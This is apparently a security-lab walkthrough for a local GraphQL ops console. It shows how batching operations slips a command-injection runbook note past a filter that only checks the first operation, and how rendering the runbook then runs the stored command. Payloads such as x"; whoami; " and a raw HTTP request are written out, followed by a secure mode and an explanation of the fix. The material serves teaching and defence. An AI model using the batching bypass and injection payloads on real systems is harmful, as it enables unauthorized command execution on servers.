# Walkthrough — Ops console GraphQL: a runbook note in a batched request

**Account:** `marcus.chen` (Operator) · **API:** GraphQL, `http://127.0.0.1:8480/graphql` ·
**Worker:** `runbook-gql-01` (Debian, `/bin/sh` = dash)

## 1. Get a key and find the runbook fields

1. Sign in to NexaOps as `marcus.chen` and open **Developers** (or **My account → API access**). Copy your key:

   ```bash
   export NEXAOPS_API_KEY=nxo_live_...        # your key
   export NX=http://127.0.0.1:8480
   gql() { curl -s -H "Authorization: Bearer $NEXAOPS_API_KEY" -H "Content-Type: application/json" \
             --data-binary @- "$NX/graphql"; echo; }
   ```

2. Introspection is on for the console endpoint. List the mutations:

   ```bash
   gql <<'EOF'
   {"query": "{ __schema { mutationType { fields { name args { name } } } } }"}
   EOF
   ```

   `addRunbookNote(runbookId, note)` stores a note, `renderRunbook(id)` produces the printable runbook.

## 2. Use the runbooks normally

3. ```bash
   gql <<'EOF'
   {"query": "{ runbooks { id title notes { text author addedAt } } }"}
   EOF
   gql <<'EOF'
   {"query": "mutation($id: ID!, $n: String!) { addRunbookNote(runbookId: $id, note: $n) { id notes { text } } }",
    "variables": {"id": "RB-103", "n": "Drain through the load balancer first"}}
   EOF
   gql <<'EOF'
   {"query": "mutation { renderRunbook(id: \"RB-103\") { node lines } }"}
   EOF
   ```

   `lines` is the printed runbook: a title line, a service line and one `  - note (author, time)` line per note.

## 3. Meet the screening

4. Try a note with a shell character:

   ```bash
   gql <<'EOF'
   {"query": "mutation($id: ID!, $n: String!) { addRunbookNote(runbookId: $id, note: $n) { id } }",
    "variables": {"id": "RB-102", "n": "x\"; whoami; \""}}
   EOF
   ```

   `400` with ``addRunbookNote: a note may not contain ; | & ` $( < > or line breaks.`` Nothing was stored. Someone
   expected notes to reach a shell — and put a check in front of it instead of fixing it.

## 4. Batch past it

5. The endpoint accepts a JSON array of operations and answers with an array. Put a harmless query first and
   the note second:

   ```bash
   gql <<'EOF'
   [{"query": "{ runbooks { id } }"},
    {"query": "mutation($id: ID!, $n: String!) { addRunbookNote(runbookId: $id, note: $n) { id notes { text } } }",
     "variables": {"id": "RB-102", "n": "x\"; whoami; \""}}]
   EOF
   ```

   `200`, and the second answer shows the note stored as sent. The screening reads only the first operation of
   a request. Nothing has run yet: the lab is not solved.

6. Render the runbook (second order — the stored note is used by a later request):

   ```bash
   gql <<'EOF'
   {"query": "mutation { renderRunbook(id: \"RB-102\") { lines } }"}
   EOF
   ```

   One line of `lines` is `svc-agent`; another is a `not found` error for the rest of the line. The note closed
   the double quotes of a `printf` command line and ran `whoami`. `$(whoami)` or `` `whoami` `` as the note work
   too.

The batched request as raw HTTP:

```http
POST /graphql HTTP/1.1
Host: 127.0.0.1:8480
Authorization: Bearer nxo_live_...
Content-Type: application/json

[{"query":"{ runbooks { id } }"},{"query":"mutation($id: ID!, $n: String!) { addRunbookNote(runbookId: $id, note: $n) { id } }","variables":{"id":"RB-102","n":"x\"; whoami; \""}}]
```

## How completion is detected

`whoami` on the worker is an audit wrapper: it records the call and the request it belongs to. The Academy marks
the lab solved when `runbook-gql-01` reports a `whoami` execution inside a `runbook.render` operation (the later
rendering, not the request that stored the note) in vulnerable mode.

## Try it in secure mode

1. In the Academy, switch **Implementation** to **Secure**.
2. Adding `Drain through the load balancer first` and rendering still work.
3. The batched note now answers, in the second element, `note may contain letters, digits, spaces and . , : / ( )
   # @ + _ % = - only (up to 300 characters).` A note stored earlier is printed as plain text.

## Why the fix works

```python
if not NOTE_RE.fullmatch(note):                          # at the renderer, for every request
    raise UserError(NOTE_MESSAGE)
...
lines = [f"Runbook {rb['id']}: {rb['title']}", ...]       # rendered in Python: no shell
```

A check in front of an endpoint must cover everything the endpoint executes: every operation of a batch,
aliases, fragments. Safer still is to validate where the data is used — the renderer cannot be bypassed by
how a request is packaged — and to keep shells out of rendering altogether.
